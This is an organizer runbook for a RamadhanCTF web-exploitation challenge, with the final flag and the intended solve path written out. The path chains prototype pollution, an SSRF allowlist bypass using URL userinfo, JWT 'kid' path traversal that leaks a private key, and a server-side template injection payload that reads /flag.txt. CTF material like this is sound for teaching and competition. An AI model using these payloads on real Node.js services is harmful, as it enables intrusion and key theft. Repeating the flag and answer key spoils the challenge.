# Organizer Runbook - Qiyam Ledger

## Metadata
- Category: Web Exploitation
- Difficulty: Hard
- Public Port: 126
- Final Flag: `RAMADHANCTF{ya_allah_admin_moga_sering_lolos_finalist_ctf_aamiin_7f3a9c_x0r42_uaf19_ssti77}`

## Service Overview
- nginx (public reverse proxy, deny `/internal/*`)
- app (auth, profile, report, admin export, internal debug route)
- worker (queue consumer, URL fetcher)
- postgres (users/reports)
- redis (queue)

## Intended Vulnerability Chain
1. Prototype pollution in theme merge (`app/src/lib/deepMerge.js`)
2. Polluted theme object forwarded into worker job options merge (`worker/src/jobs/reportJob.js`)
3. SSRF allowlist bypass via naive prefix check + URL userinfo (`worker/src/lib/fetcher.js`)
4. Access internal debug endpoint through SSRF (`/internal/debug/jwk`)
5. `kid` path traversal reads private key from disk (`app/src/routes/internal.js`)
6. Forge admin JWT and exploit SSTI in `/admin/export` to read `/flag.txt`

## Expected Solve Path
1. Register/login as normal user
2. Set theme with `{"theme":{"__proto__":{"isInternal":true}}}`
3. Submit report URL:
   - `http://notes.ramadhanctf.local@app:3000/internal/debug/jwk?token=<crafted-token>`
4. Crafted token header:
   - `{"alg":"RS256","kid":"../../keys/private/admin.pem"}`
5. Read leaked private key from report result
6. Sign admin JWT
7. Hit:
   - `/admin/export?tpl=<%=global.process.mainModule.require('fs').readFileSync('/flag.txt','utf8')%>`

## Deploy
```bash
cp .env.example .env
docker compose up -d --build
```

## Health Check
- `curl http://localhost:126/health`
- register/login/report flow should work

## Hint Policy
1. Hint 1 (50): Cek merge object pada fitur theme.
2. Hint 2 (75): Cek perbedaan validasi URL vs target request real worker.
3. Hint 3 (100): Perhatikan penggunaan `kid` untuk loading key file.
